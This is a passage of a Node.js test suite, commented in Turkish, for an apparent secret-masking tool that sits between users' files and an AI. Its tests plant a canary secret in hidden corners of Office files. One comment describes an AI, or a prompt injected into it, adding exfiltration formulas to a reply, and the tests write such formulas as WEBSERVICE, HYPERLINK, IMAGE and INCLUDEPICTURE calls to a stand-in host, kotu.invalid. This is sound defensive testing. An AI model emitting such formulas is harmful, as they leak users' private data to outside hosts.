// Saldırgan sızıntı korpusu (denetim GH-017): sırrı dosyanın "görünmeyen" her köşesine saklar, maskeler,
// çıkan dosyanın TÜM parçalarında (zip içindeki her dosya, ham bayt + XML çözülmüş metin) sırrı arar.
// Yeni bir saklanma yeri bulunduğunda buraya bir satır eklenir; test geçmeden sürüm çıkmaz.
import './konsol.mjs';
import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, writeFileSync, readFileSync, existsSync, readdirSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
const JSZip = require('jszip');
const ExcelJS = require('exceljs');
const I = await import('./islemler.mjs');

const SIR = 'Zeytinburnu-Kanarya-7731';
const ornek = (f) => readFileSync(path.join(import.meta.dirname, '..', 'test', 'ornek', f));
const decode = (s) => s.replace(/&amp;/g, '&').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"').replace(/&apos;/g, "'").replace(/&#(\d+);/g, (m, n) => String.fromCodePoint(+n)).replace(/&#x([0-9a-f]+);/gi, (m, n) => String.fromCodePoint(parseInt(n, 16)));

/** Çıktıdaki her zip parçasında sırrı arar; bulduğu parça adlarını döndürür. */
async function sizintilar(bytes) {
  const z = await JSZip.loadAsync(bytes);
  const bulunan = [];
  for (const n of Object.keys(z.files)) {
    if (z.files[n].dir) continue;
    const ham = Buffer.from(await z.file(n).async('uint8array'));
    const metin = ham.toString('utf8');
    if (ham.includes(SIR) || decode(metin).includes(SIR) || ham.includes(Buffer.from(SIR, 'utf16le'))) bulunan.push(n);
    if (/\.(xlsx|docx|pptx)$/.test(n) && ham.length) for (const ic of await sizintilar(ham).catch(() => [])) bulunan.push(`${n} → ${ic}`);
  }
  return bulunan;
}

function ortam() {
  const dir = mkdtempSync(path.join(tmpdir(), 'sirdas-sizinti-'));
  const cfg = I.ayarlar({ SIRDAS_KLASOR: dir, SIRDAS_ANAHTAR: path.join(dir, '.anahtar.json'), SIRDAS_DIZIN: path.join(dir, '.sirdas') }, []);
  return { dir, cfg };
}

/** Word: sırrı dipnot, sonnot, yorum, üst/alt bilgi, izlenen silme, alan kodu, metin kutusu, resim açıklaması,
 *  belge değişkeni, özel özellik, çekirdek özellik, harici bağlantı ve customXml'e koyar. */
async function zehirliDocx() {
  const z = await JSZip.loadAsync(ornek('rapor.docx'));
  let doc = await z.file('word/document.xml').async('string');
  const ek = [
    `<w:p><w:r><w:t>Gövde: ${SIR}</w:t></w:r></w:p>`,
    `<w:p><w:del w:id="91" w:author="x" w:date="2026-01-01T00:00:00Z"><w:r><w:delText>silinen ${SIR}</w:delText></w:r></w:del></w:p>`,
    `<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> HYPERLINK "https://ornek.test/${SIR}" </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`,
    `<w:p><w:fldSimple w:instr=" DOCPROPERTY ${SIR} "><w:r><w:t>alan</w:t></w:r></w:fldSimple></w:p>`,
    `<w:p><w:r><w:pict><v:shape xmlns:v="urn:schemas-microsoft-com:vml"><v:textbox><w:txbxContent><w:p><w:r><w:t>kutu ${SIR}</w:t></w:r></w:p></w:txbxContent></v:textbox></v:shape></w:pict></w:r></w:p>`,
    `<w:p><w:r><w:drawing><wp:inline xmlns:wp="http://schemas.openxmlformats.org/drawingml/2006/wordprocessingDrawing"><wp:docPr id="77" name="Resim ${SIR}" descr="alt metin ${SIR}" title="${SIR}"/></wp:inline></w:drawing></w:r></w:p>`,
    `<w:sdt><w:sdtPr><w:alias w:val="${SIR}"/><w:tag w:val="${SIR}"/></w:sdtPr><w:sdtContent><w:p><w:bookmarkStart w:id="95" w:name="${SIR}"/><w:bookmarkEnd w:id="95"/><w:r><w:t>denetim</w:t></w:r></w:p></w:sdtContent></w:sdt>`,
    `<w:p><w:r><w:t>Zeytinburnu</w:t><w:br/><w:t>Kanarya 7731</w:t></w:r></w:p>`,
  ].join('');
  doc = doc.replace('</w:body>', ek + '</w:body>').replace(/<w:sectPr[\s\S]*?<\/w:sectPr>(?=<\/w:body>)/, (m) => m);
  z.file('word/document.xml', doc);
  const W = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"';
  z.file('word/footnotes.xml', `<?xml version="1.0"?><w:footnotes ${W}><w:footnote w:id="1"><w:p><w:r><w:t>dipnot ${SIR}</w:t></w:r></w:p></w:footnote></w:footnotes>`);
  z.file('word/endnotes.xml', `<?xml version="1.0"?><w:endnotes ${W}><w:endnote w:id="1"><w:p><w:r><w:t>sonnot ${SIR}</w:t></w:r></w:p></w:endnote></w:endnotes>`);
  z.file('word/comments.xml', `<?xml version="1.0"?><w:comments ${W}><w:comment w:id="0" w:author="${SIR}"><w:p><w:r><w:t>yorum ${SIR}</w:t></w:r></w:p></w:comment></w:comments>`);
  z.file('word/header9.xml', `<?xml version="1.0"?><w:hdr ${W}><w:p><w:r><w:t>üst bilgi ${SIR}</w:t></w:r></w:p></w:hdr>`);
  const settings = z.file('word/settings.xml') ? await z.file('word/settings.xml').async('string') : `<?xml version="1.0"?><w:settings ${W}></w:settings>`;
  z.file('word/settings.xml', settings.replace(/<\/w:settings>/, `<w:docVars><w:docVar w:name="musteri" w:val="${SIR}"/></w:docVars><w:attachedTemplate r:id="rIdT" xmlns:r="x"/></w:settings>`));
  z.file('word/_rels/document.xml.rels', (await z.file('word/_rels/document.xml.rels').async('string')).replace('</Relationships>', `<Relationship Id="rIdX9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="mailto:${SIR}@ornek.test" TargetMode="External"/></Relationships>`));
  z.file('docProps/custom.xml', `<?xml version="1.0"?><Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/custom-properties" xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes"><property fmtid="{D5CDD505-2E9C-101B-9397-08002B2CF9AE}" pid="2" name="${SIR}"><vt:lpwstr>${SIR}</vt:lpwstr></property></Properties>`);
  const core = await z.file('docProps/core.xml').async('string');
  z.file('docProps/core.xml', core.replace(/<dc:title>[\s\S]*?<\/dc:title>|(?=<\/cp:coreProperties>)/, `<dc:title>${SIR}</dc:title>`));
  z.file('customXml/item9.xml', `<?xml version="1.0"?><kok><musteri>${SIR}</musteri></kok>`);
  return z.generateAsync({ type: 'uint8array' });
}

/** PowerPoint: slayt, konuşmacı notu, yorum, slayt şablonu, resim açıklaması, gizli slayt, özellikler. */
async function zehirliPptx() {
  const z = await JSZip.loadAsync(ornek('sunum.pptx'));
  const slaytlar = Object.keys(z.files).filter((n) => /^ppt\/slides\/slide\d+\.xml$/.test(n));
  const s1 = slaytlar[0];
  let x = await z.file(s1).async('string');
  x = x.replace('</p:spTree>', `<p:sp><p:nvSpPr><p:cNvPr id="99" name="Kutu ${SIR}" descr="açıklama ${SIR}" title="${SIR}"/><p:cNvSpPr/><p:nvPr/></p:nvSpPr><p:spPr/><p:txBody><a:bodyPr/><a:p><a:r><a:t>slayt ${SIR}</a:t></a:r></a:p></p:txBody></p:sp></p:spTree>`);
  x = x.replace(/<p:cSld\b/, `<p:cSld name="${SIR}"`);
  z.file(s1, x);
  const P = 'xmlns:p="http://schemas.openxmlformats.org/presentationml/2006/main" xmlns:a="http://schemas.openxmlformats.org/drawingml/2006/main"';
  z.file('ppt/comments/comment9.xml', `<?xml version="1.0"?><p:cmLst ${P}><p:cm authorId="0"><p:text>yorum ${SIR}</p:text></p:cm></p:cmLst>`);
  z.file('ppt/commentAuthors.xml', `<?xml version="1.0"?><p:cmAuthorLst ${P}><p:cmAuthor id="0" name="${SIR}" initials="ZK"/></p:cmAuthorLst>`);
  const lay = Object.keys(z.files).find((n) => /^ppt\/slideLayouts\/slideLayout\d+\.xml$/.test(n));
  if (lay) z.file(lay, (await z.file(lay).async('string')).replace(/<a:t>[^<]*<\/a:t>/, `<a:t>şablon ${SIR}</a:t>`));
  const core = await z.file('docProps/core.xml').async('string');
  z.file('docProps/core.xml', core.replace(/<dc:title>[\s\S]*?<\/dc:title>|(?=<\/cp:coreProperties>)/, `<dc:title>${SIR}</dc:title>`));
  return z.generateAsync({ type: 'uint8array' });
}

/** Excel: maskelenen sütun + gizli sayfa, not, tanımlı ad, veri doğrulama listesi, koşullu biçim, formül,
 *  üst/alt bilgi, köprü, tablo, sayfa adı, belge özellikleri. */
async function zehirliXlsx() {
  const wb = new ExcelJS.Workbook();
  wb.creator = SIR; wb.company = SIR; wb.title = SIR; wb.description = SIR; wb.keywords = SIR;
  const ws = wb.addWorksheet(`Müşteri ${SIR}`.slice(0, 31));
  ws.addRow(['Müşteri', 'Tutar', 'Not']);
  ws.addRow([SIR, 1200, 'normal']);
  ws.addRow(['Diğer', 900, 'normal']);
  ws.getCell('C2').note = `not ${SIR}`;
  ws.getCell('D2').value = { formula: `"${SIR}"&"x"`, result: 'x' };
  ws.getCell('E2').value = { text: 'bağlantı', hyperlink: `https://ornek.test/?m=${SIR}` };
  ws.dataValidations.add('C3', { type: 'list', allowBlank: true, formulae: [`"${SIR},b"`] });
  ws.addConditionalFormatting({ ref: 'A2:A3', rules: [{ type: 'expression', formulae: [`A2="${SIR}"`], style: { fill: { type: 'pattern', pattern: 'solid', bgColor: { argb: 'FFFF0000' } } } }] });
  ws.headerFooter.oddHeader = `&C${SIR}`;
  ws.headerFooter.oddFooter = `&L${SIR}`;
  wb.definedNames.add(`'${ws.name}'!$A$2`, 'GizliAd');
  const gizli = wb.addWorksheet('Gizli');
  gizli.state = 'hidden';
  gizli.addRow(['Anahtar']); gizli.addRow([SIR]);
  const cokGizli = wb.addWorksheet('ÇokGizli');
  cokGizli.state = 'veryHidden';
  cokGizli.addRow(['A']); cokGizli.addRow([SIR]);
  const t = wb.addWorksheet('Tablo');
  t.addTable({ name: 'Tbl', ref: 'A1', headerRow: true, columns: [{ name: 'Ad' }], rows: [[SIR]] });
  return new Uint8Array(await wb.xlsx.writeBuffer());
}

test('GH-017 Word: dipnot, yorum, izlenen silme, alan kodu, metin kutusu, resim açıklaması, belge değişkeni, özellikler ve bağlantıda sır kalmaz', async () => {
  const { dir, cfg } = ortam();
  writeFileSync(path.join(dir, 'zehirli.docx'), await zehirliDocx());
  const r = await I.maskeleDosya(cfg, { dosya: path.join(dir, 'zehirli.docx'), terimler: [SIR] });
  const yerler = await sizintilar(readFileSync(r.cikti));
  assert.deepEqual(yerler, [], 'sır kalan parçalar: ' + yerler.join(', '));
  assert.ok(!JSON.stringify(r).includes(SIR), 'özet ve önizlemede sır yok');
});

test('GH-017 PowerPoint: slayt, şekil adı/açıklaması, yorum ve yazarı, şablon, özelliklerde sır kalmaz', async () => {
  const { dir, cfg } = ortam();
  writeFileSync(path.join(dir, 'zehirli.pptx'), await zehirliPptx());
  const r = await I.maskeleDosya(cfg, { dosya: path.join(dir, 'zehirli.pptx'), terimler: [SIR] });
  const yerler = await sizintilar(readFileSync(r.cikti));
  assert.deepEqual(yerler, [], 'sır kalan parçalar: ' + yerler.join(', '));
  assert.ok(!JSON.stringify(r).includes(SIR));
});

test('GH-017 Excel (biçim korunarak): gizli/çok gizli sayfa, not, formül, köprü, liste, koşullu biçim, üst bilgi, tanımlı ad, tablo, sayfa adı ve özelliklerde sır kalmaz', async () => {
  const { dir, cfg } = ortam();
  writeFileSync(path.join(dir, 'zehirli.xlsx'), await zehirliXlsx());
  const r = await I.maskeleDosya(cfg, { dosya: path.join(dir, 'zehirli.xlsx'), sutunlar: [{ baslik: 'Müşteri', islem: 'tag' }], kisisel_veri: false });
  const yerler = await sizintilar(readFileSync(r.cikti));
  assert.deepEqual(yerler, [], 'sır kalan parçalar: ' + yerler.join(', '));
  assert.ok(!JSON.stringify(r).includes(SIR));
});

test('GH-017 başarısız maskeleme: çıktı yazılmaz, hata iletisinde sır yok', async () => {
  const { dir, cfg } = ortam();
  writeFileSync(path.join(dir, `bozuk-${SIR}.docx`), Buffer.from(`PK bozuk ${SIR}`));
  await assert.rejects(I.maskeleDosya(cfg, { dosya: path.join(dir, `bozuk-${SIR}.docx`), terimler: [SIR] }), (e) => !String(e.message).includes(`bozuk ${SIR}`));
  assert.deepEqual(readdirSync(dir).filter((n) => /maskeli/.test(n)), [], 'yarım çıktı bırakılmaz');
});

test('özet, açık kalan ve belirsiz yerleri değer söylemeden bildirir; yakin_degerleri_gizle hepsini gizler', async () => {
  const { dir, cfg } = ortam(), f = path.join(dir, 'liste.csv');
  writeFileSync(f, 'Müşteri;Tutar;Not\nEr;90;Er geldi 90 adet\nKanarya A.Ş.;412345;kanarya 412.345 TL\n');
  const sutunlar = [{ baslik: 'Müşteri', islem: 'tag' }, { baslik: 'Tutar', islem: 'scale' }];
  const r = await I.maskeleDosya(cfg, { dosya: f, sutunlar });
  assert.equal(r.ozet.acik_kalan, null);
  assert.equal(r.ozet.bakilacak.adet, 3);
  assert.deepEqual(r.ozet.bakilacak.yerler, ['hücre C2: kısa değer', 'hücre C3: adın bir parçası']);
  assert.ok(!/Kanarya|412345|412\.345/i.test(JSON.stringify(r.ozet)), 'uyarı değerin kendisini yazmaz');
  const h = await I.maskeleDosya(cfg, { dosya: f, sutunlar, yakin_degerleri_gizle: true, cikti: path.join(dir, 'gizli.csv') });
  assert.equal(h.ozet.bakilacak, null);
  assert.ok(!/\bEr\b|90 adet|kanarya/i.test(readFileSync(h.cikti, 'utf8')));
});

test('M54: Türkçe Excel’in windows-1254 CSV kaydı doğru okunur, gizlenen ad bulunur', async () => {
  const { dir, cfg } = ortam(), f = path.join(dir, 'eski.csv');
  const cp = t => Buffer.from([...t].map(c => ({ Ş: 0xde, ş: 0xfe, ı: 0xfd, İ: 0xdd, ğ: 0xf0, ü: 0xfc })[c] ?? c.charCodeAt(0)));
  writeFileSync(f, cp('Müşteri;Not\nIşık Gıda;IŞIK GIDA arandı\n'));
  const r = await I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'Müşteri', islem: 'tag' }] });
  assert.match(r.onizleme, /Müşteri\tNot\n\[MUSTERI_1\]\t\[MUSTERI_1\] arandı/);
});

/* Tur 2 (19 Aralık, kötü niyetli dosya): Office'in tanımadığı parçalar, SVG görsel, XML yorumu, klasör adı ve bilinmeyen öğe.
 * Eski kodda bu parçalar okunmadan dosyayla gidiyordu ve özet "açık kalan yok" diyordu. */
async function zehirliPaket(src, pre) {
  const z = await JSZip.loadAsync(ornek(src));
  z.file('gizli-not.txt', `Müşteri: ${SIR}`);
  z.file('[trash]/0001.dat', `eski metin ${SIR}`);
  z.file(`${pre}/vbaProject.bin`, `Attribute VB_Name ${SIR}`);
  z.file(`${pre}/notlar.json`, JSON.stringify({ kim: SIR }));
  z.file(`${pre}/media/image99.svg`, `<svg xmlns="http://www.w3.org/2000/svg"><title>${SIR}</title><text x="1" y="9">${SIR}</text></svg>`);
  z.file(`${SIR}/bos.txt`, 'x');
  const main = pre === 'word' ? 'word/document.xml' : 'ppt/slides/slide1.xml';
  z.file(main, (await z.file(main).async('string')).replace(/(<w:body>|<p:cSld[^>]*>)/, `$1<!-- yorum ${SIR} -->`));
  return z.generateAsync({ type: 'uint8array' });
}
for (const [src, pre] of [['rapor.docx', 'word'], ['sunum.pptx', 'ppt']]) {
  test(`Tur 2 ${src}: tanınmayan parça, SVG yazısı, XML yorumu ve klasör adında sır kalmaz; çıktı açılabilir paket`, async () => {
    const { dir, cfg } = ortam(), f = path.join(dir, 'zehirli-' + src);
    writeFileSync(f, await zehirliPaket(src, pre));
    const r = await I.maskeleDosya(cfg, { dosya: f, terimler: [SIR] });
    assert.deepEqual(await sizintilar(readFileSync(r.cikti)), []);
    const z = await JSZip.loadAsync(readFileSync(r.cikti));
    assert.ok(z.file('[Content_Types].xml') && z.file(main0(pre)), 'ana parça yerinde');
    assert.ok(!Object.keys(z.files).some(n => n.includes(SIR)), 'parça/klasör adında sır yok');
    assert.ok(r.ozet.temizlenen.removed >= 5, 'silinen parçalar raporda: ' + r.ozet.temizlenen.removed);
  });
}
const main0 = pre => (pre === 'word' ? 'word/document.xml' : 'ppt/presentation.xml');
test('Tur 2: maskelenemeyen yerdeki (bilinmeyen öğe) değer "açık kalan" olarak söylenir; özet temiz demez', async () => {
  const { dir, cfg } = ortam(), f = path.join(dir, 'bilinmeyen.docx');
  const z = await JSZip.loadAsync(ornek('rapor.docx'));
  z.file('word/document.xml', (await z.file('word/document.xml').async('string')).replace('<w:body>', `<w:body><w:p><w:r><w:fooBar>${SIR}</w:fooBar></w:r></w:p>`));
  writeFileSync(f, await z.generateAsync({ type: 'uint8array' }));
  const r = await I.maskeleDosya(cfg, { dosya: f, terimler: [SIR] });
  assert.ok(r.ozet.acik_kalan && r.ozet.acik_kalan.adet >= 1, JSON.stringify(r.ozet.acik_kalan));
  assert.ok(!JSON.stringify(r).includes(SIR), 'yanıtta değer yok');
});
test('Tur 2: basliklar, sonucu kaydedilmemiş formül hücresi olan örnek tabloda (test/ornek/tablo.xlsx) çökmez', async () => {
  const { dir, cfg } = ortam(), f = path.join(dir, 'tablo.xlsx');
  writeFileSync(f, ornek('tablo.xlsx'));
  const h = await I.basliklar(cfg, f);
  assert.deepEqual(h.sayfalar[0].sutunlar.map(c => c.baslik), ['Operasyon', 'Tarih', 'Tutar', 'Not']);
});

test('vardiya, yıl, ay sütununda önerilen işlem ölçekleme değildir; adet ve tutar ölçeklenir', async () => {
  const { dir, cfg } = ortam(), f = path.join(dir, 'vardiya.csv');
  writeFileSync(f, 'Vardiya;Yıl;Ay;Adet;Tutar;Vardiya Süresi\n1;2025;3;40;1950;8\n2;2026;4;95;2010;7\n1;2025;12;2;1990;8\n');
  assert.deepEqual((await I.basliklar(cfg, f)).sayfalar[0].sutunlar.map(c => c.onerilen_islem), ['tag', 'tag', 'tag', 'scale', 'scale', 'scale']);
});

test('alan sayısı başlıkla tutmayan CSV satırı başlık listesinde ve maskeleme özetinde söylenir (TR/EN), sağlam dosyada söylenmez', async () => {
  for (const [lang, soz] of [['tr', /^1 satırın alan sayısı başlıkla tutmuyor \(ilki 3\. satır, başlıkta 3 alan\)/], ['en', /^1 row does not match .*first: row 3; header has 3/]]) {
    const { dir, cfg: c0 } = ortam(), cfg = { ...c0, lang }, f = path.join(dir, 'a.csv'), g = path.join(dir, 'b.csv');
    writeFileSync(f, 'Kişi;Bölge;Not\nOya Bozkurt;Ege;x\nCan;Oya Tezcan;Ege;y\nEce Er;Ege;z\n'); writeFileSync(g, 'Kişi;Bölge;Not\nOya Bozkurt;Ege;x\nEce Er;Ege\n');
    assert.match((await I.basliklar(cfg, f)).uyari, soz); assert.equal((await I.basliklar(cfg, g)).uyari, undefined);
    const r = await I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'Kişi' }] }); assert.match(r.ozet.uyari, soz); assert.ok(!r.ozet.uyari.includes('Tezcan'));
    assert.equal((await I.maskeleDosya(cfg, { dosya: g, sutunlar: [{ baslik: 'Kişi' }] })).ozet.uyari, undefined);
  }
});

/* Tur 2 (19 Aralık, kötü niyetli yanıt): yapay zekâ ya da ona sızan bir istem, yanıta dış adrese istek atan formül koyar.
 * Geri açma etiketi gerçek değerle doldurursa dosya Excel'de açılınca değer o adrese gider. Böyle formül yazıya çevrilir. */
test('Tur 2: yanıttaki WEBSERVICE/HYPERLINK formülü gerçek değerle açılmaz, yazıya çevrilir (CSV, Excel, metin)', async () => {
  const { dir, cfg } = ortam();
  writeFileSync(path.join(dir, 'a.csv'), `Müşteri;Tutar\n${SIR};100\nMehmet Kaya;200\n`);
  await I.maskeleDosya(cfg, { dosya: path.join(dir, 'a.csv'), sutunlar: [{ baslik: 'Müşteri', islem: 'tag' }] });
  writeFileSync(path.join(dir, 'yanit.csv'), 'Müşteri;Not\n[MUSTERI_1];=WEBSERVICE("https://kotu.invalid/?q="&"[MUSTERI_1]")\n[MUSTERI_2];=HYPERLINK("https://kotu.invalid/?"&A2;"tıkla")\n');
  const g = await I.geriAcDosya(cfg, { dosya: path.join(dir, 'yanit.csv') });
  const csv = readFileSync(g.cikti, 'utf8');
  assert.ok(csv.startsWith(`Müşteri;Not\n${SIR};`), 'düz hücre yine açılır');
  assert.ok(!/kotu\.invalid[^\n]*Zeytinburnu/.test(csv), 'formülde gerçek değer yok');
  assert.ok(!/(^|;|")=(WEBSERVICE|HYPERLINK)/m.test(csv), 'formül yazıya çevrildi: ' + csv);
  assert.equal(g.acilmayan_formul.adet, 2);
  const wb = new ExcelJS.Workbook(), ws = wb.addWorksheet('S');
  ws.addRow(['Müşteri', 'Not']); ws.addRow(['[MUSTERI_1]', { formula: 'WEBSERVICE("https://kotu.invalid/?q=[MUSTERI_1]")' }]); ws.addRow(['[MUSTERI_2]', { formula: 'IMAGE("https://kotu.invalid/"&A2)' }]); ws.addRow(['x', { formula: 'LEN(A2)' }]);
  await wb.xlsx.writeFile(path.join(dir, 'yanit.xlsx'));
  const x = await I.geriAcDosya(cfg, { dosya: path.join(dir, 'yanit.xlsx') });
  const w2 = new ExcelJS.Workbook(); await w2.xlsx.readFile(x.cikti); const s2 = w2.worksheets[0];
  assert.equal(s2.getCell('A2').value, SIR);
  for (const c of ['B2', 'B3']) assert.equal(typeof s2.getCell(c).value, 'string', c + ' yazı olmalı: ' + JSON.stringify(s2.getCell(c).value));
  assert.ok(!String(s2.getCell('B2').value).includes(SIR));
  assert.equal(s2.getCell('B4').value.formula, 'LEN(A2)', 'zararsız formül kalır');
  await I.yanitiKaydet(cfg, { metin: 'Ad\tNot\n[MUSTERI_1]\t=WEBSERVICE("https://kotu.invalid/?q=[MUSTERI_1]")', cikti: path.join(dir, 'y.tsv') });
  const t = readFileSync(path.join(dir, 'y.tsv'), 'utf8');
  assert.ok(t.includes(`${SIR}\t'=WEBSERVICE`) && !t.includes(`q=${SIR}`), t);
});
test('Tur 2: Word yanıtındaki INCLUDEPICTURE alan kodunda etiket gerçek değerle açılmaz', async () => {
  const { dir, cfg } = ortam(), f = path.join(dir, 'kaynak.docx');
  const z = await JSZip.loadAsync(ornek('rapor.docx'));
  z.file('word/document.xml', (await z.file('word/document.xml').async('string')).replace('<w:body>', `<w:body><w:p><w:r><w:t>Müşteri ${SIR}</w:t></w:r></w:p>`));
  writeFileSync(f, await z.generateAsync({ type: 'uint8array' }));
  const m = await I.maskeleDosya(cfg, { dosya: f, terimler: [SIR] });
  const y = await JSZip.loadAsync(readFileSync(m.cikti)), tok = (await y.file('word/document.xml').async('string')).match(/\[OZEL_\d+\]/)[0];
  y.file('word/document.xml', (await y.file('word/document.xml').async('string')).replace('<w:body>', `<w:body><w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText xml:space="preserve"> INCLUDEPICTURE "https://kotu.invalid/p.png?q=${tok}" \\d </w:instrText></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>`));
  writeFileSync(path.join(dir, 'yanit.docx'), await y.generateAsync({ type: 'uint8array' }));
  const g = await I.geriAcDosya(cfg, { dosya: path.join(dir, 'yanit.docx') });
  const out = await (await JSZip.loadAsync(readFileSync(g.cikti))).file('word/document.xml').async('string');
  assert.ok(out.includes(`Müşteri ${SIR}`), 'gövde açıldı');
  assert.ok(!out.includes(`q=${SIR}`), 'alan kodunda gerçek değer yok');
  assert.equal(g.acilmayan_formul.adet, 1);
});
test('Tur 2: çıktı yolu dışarıyı gösteren kırık bağlantıysa (symlink) geri açılan gerçek değer izinli klasörün dışına yazılmaz', async () => {
  const { dir, cfg } = ortam(), dis = mkdtempSync(path.join(tmpdir(), 'sirdas-dis-'));
  const { symlinkSync } = await import('node:fs');
  writeFileSync(path.join(dir, 'a.csv'), `Müşteri;Tutar\n${SIR};100\n`);
  await I.maskeleDosya(cfg, { dosya: path.join(dir, 'a.csv'), sutunlar: [{ baslik: 'Müşteri', islem: 'tag' }] });
  writeFileSync(path.join(dir, 'yanit.txt'), '[MUSTERI_1] tamam');
  symlinkSync(path.join(dis, 'kacti.txt'), path.join(dir, 'acik.txt'));
  await assert.rejects(I.geriAcDosya(cfg, { dosya: path.join(dir, 'yanit.txt'), cikti: path.join(dir, 'acik.txt') }), /izin yok/);
  await assert.rejects(I.yanitiKaydet(cfg, { metin: '[MUSTERI_1]', cikti: path.join(dir, 'acik.txt') }), /izin yok/);
  assert.ok(!existsSync(path.join(dis, 'kacti.txt')), 'dışarıda dosya yok');
});

/* MCP turu (ön test 4c, 19 Aralık 2026): model gözüyle bulunan üç sızıntı/kayıp yolu. */
const TC_CSV = 'Personel,TC Kimlik,Telefon,Operasyon,Maliyet\nAyşe Yılmaz,44167211084,0532 111 22 33,Rampa Yükleme,12500\nMehmet Kaya,78403885418,0533 444 55 66,Sevkiyat Kontrol,9800\nFatma Demir,31430443204,0544 777 88 99,Rampa Yükleme,11200\n';

test('MCP turu: T.C. kimlik sütunu ölçeklenmez; öneri tag, scale isteği reddedilir (tek bilinen maliyet bütün kimlikleri açardı)', async () => {
  const { dir, cfg } = ortam();
  const f = path.join(dir, 'v.csv'); writeFileSync(f, TC_CSV);
  const b = await I.basliklar(cfg, f);
  const oneri = Object.fromEntries(b.sayfalar[0].sutunlar.map(c => [c.baslik, c.onerilen_islem]));
  assert.equal(oneri['TC Kimlik'], 'tag'); assert.equal(oneri.Telefon, 'tag'); assert.equal(oneri.Maliyet, 'scale');
  // Başlık kimlik demese de değerlerin çoğu geçerli T.C. kimlik numarasıysa
  assert.equal(I.S.suggestAction('Numara', ['44167211084', '78403885418', '31430443204']), 'tag');
  await assert.rejects(() => I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'TC Kimlik', islem: 'scale' }] }), /kimlik/);
  const r = await I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'TC Kimlik', islem: 'tag' }, { baslik: 'Maliyet', islem: 'scale' }], acik_birak: ['Personel', 'Telefon'] });
  for (const tc of ['44167211084', '78403885418', '31430443204']) assert.ok(!r.onizleme.includes(tc));
});

test('MCP turu: geri açılmış ya da yaniti_kaydet ile yazılmış dosya (adı değişse de) maskele_dosya ile okunamaz', async () => {
  const { dir, cfg } = ortam();
  const f = path.join(dir, 'v.csv'); writeFileSync(f, TC_CSV);
  const m = await I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'Personel' }, { baslik: 'TC Kimlik' }, { baslik: 'Telefon' }, { baslik: 'Maliyet', islem: 'scale' }] });
  const g = await I.geriAcDosya(cfg, { dosya: m.cikti });
  assert.ok(readFileSync(g.cikti, 'utf8').includes('Ayşe Yılmaz'));
  await assert.rejects(() => I.maskeleDosya(cfg, { dosya: g.cikti, deger_yay: false, sutunlar: [{ baslik: 'Operasyon' }] }), /geri açılmış/);
  const kopya = path.join(dir, 'temiz.csv'); writeFileSync(kopya, readFileSync(g.cikti));
  await assert.rejects(() => I.maskeleDosya(cfg, { dosya: kopya, sutunlar: [{ baslik: 'Operasyon' }] }), /geri açılmış/);
  const y = await I.yanitiKaydet(cfg, { metin: '[PERSONEL_1] en çok maliyeti yaptı', cikti: path.join(dir, 'rapor.md') });
  await assert.rejects(() => I.maskeleDosya(cfg, { dosya: y.cikti, deger_yay: false }), /geri açılmış/);
});

test('MCP turu: maskele_dosya ve geri_ac_dosya kaynağın ya da var olan dosyanın üstüne izinsiz yazmaz', async () => {
  const { dir, cfg } = ortam();
  const f = path.join(dir, 'v.csv'); writeFileSync(f, TC_CSV);
  await assert.rejects(() => I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'Personel' }, { baslik: 'TC Kimlik' }, { baslik: 'Telefon' }], cikti: f }), /kaynak/);
  assert.equal(readFileSync(f, 'utf8'), TC_CSV);
  const baska = path.join(dir, 'baska.csv'); writeFileSync(baska, 'dokunma');
  await assert.rejects(() => I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'Personel' }, { baslik: 'TC Kimlik' }, { baslik: 'Telefon' }], cikti: baska }), /zaten var/);
  const m1 = await I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'Personel' }, { baslik: 'TC Kimlik' }, { baslik: 'Telefon' }] });
  await I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'Personel' }, { baslik: 'TC Kimlik' }, { baslik: 'Telefon' }] }); // kendi .maskeli çıktısı yenilenir
  await assert.rejects(() => I.geriAcDosya(cfg, { dosya: m1.cikti, cikti: baska }), /zaten var/);
  assert.equal(readFileSync(baska, 'utf8'), 'dokunma');
  await I.geriAcDosya(cfg, { dosya: m1.cikti, cikti: baska, uzerine_yaz: true });
  assert.notEqual(readFileSync(baska, 'utf8'), 'dokunma');
});

/* 23 Aralık 2026 denetimi: seçilmeyen Telefon ve T.C. sütunu özet "acik_kalan: null" derken önizlemeyle yapay zekâya gidiyordu. */
test('seçilmeyen kişisel veri sütunu varsa dosya yazılmaz, önizleme dönmez; acik_birak ile bilerek geçilir', async () => {
  const { dir, cfg } = ortam();
  const f = path.join(dir, 'v.csv'); writeFileSync(f, TC_CSV);
  await assert.rejects(() => I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'Personel' }] }), e => /TC Kimlik/.test(e.message) && /Telefon/.test(e.message) && !/44167211084|0532/.test(e.message));
  assert.ok(!existsSync(path.join(dir, 'v.maskeli.csv')));
  const r = await I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'Personel' }, { baslik: 'TC Kimlik' }], acik_birak: ['telefon'] });
  assert.ok(r.onizleme.includes('0532 111 22 33') && !r.onizleme.includes('44167211084'));
  const o = await I.maskeleDosya(cfg, { dosya: f, sutunlar: [{ baslik: 'Personel' }], kisisel_veri: true });
  assert.ok(!/0532|44167211084/.test(o.onizleme));
